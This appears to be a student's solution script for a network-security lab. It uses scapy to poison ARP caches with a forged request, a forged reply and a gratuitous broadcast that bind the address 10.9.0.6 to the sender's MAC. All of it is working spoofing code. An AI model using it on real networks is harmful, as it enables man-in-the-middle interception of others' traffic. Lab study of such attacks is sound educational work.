#!/usr/bin/python3


# sysctl net.ipv4.ip_forward = 1

from scapy.all import *

# TASK 1A

TARGET_IP = "10.9.0.5"
FAKE_IP = "10.9.0.6"
MY_IP = get_if_addr(conf.iface)
MY_MAC = get_if_hwaddr(conf.iface)

arp = ARP()
arp.psrc = FAKE_IP
arp.hwsrc = MY_MAC
arp.pdst = TARGET_IP
arp.hwdst = getmacbyip(TARGET_IP)
arp.op = 1
send(arp, verbose=False)
print("TASK-1A Complete!!")

# TASK 1B

arp.op = 2
send(arp, verbose=False)
print("TASK-1B Complete!!")

# TASK 1C
eth = Ether()
eth.dst = "ff:ff:ff:ff:ff:ff"
eth.src = MY_MAC

arp = ARP()
arp.psrc = FAKE_IP
arp.pdst = FAKE_IP
arp.hwsrc = MY_MAC
arp.hwdst = "ff:ff:ff:ff:ff:ff"
arp.op = 1

frame = eth / arp

sendp(frame)
print("TASK-1C Complete!!")
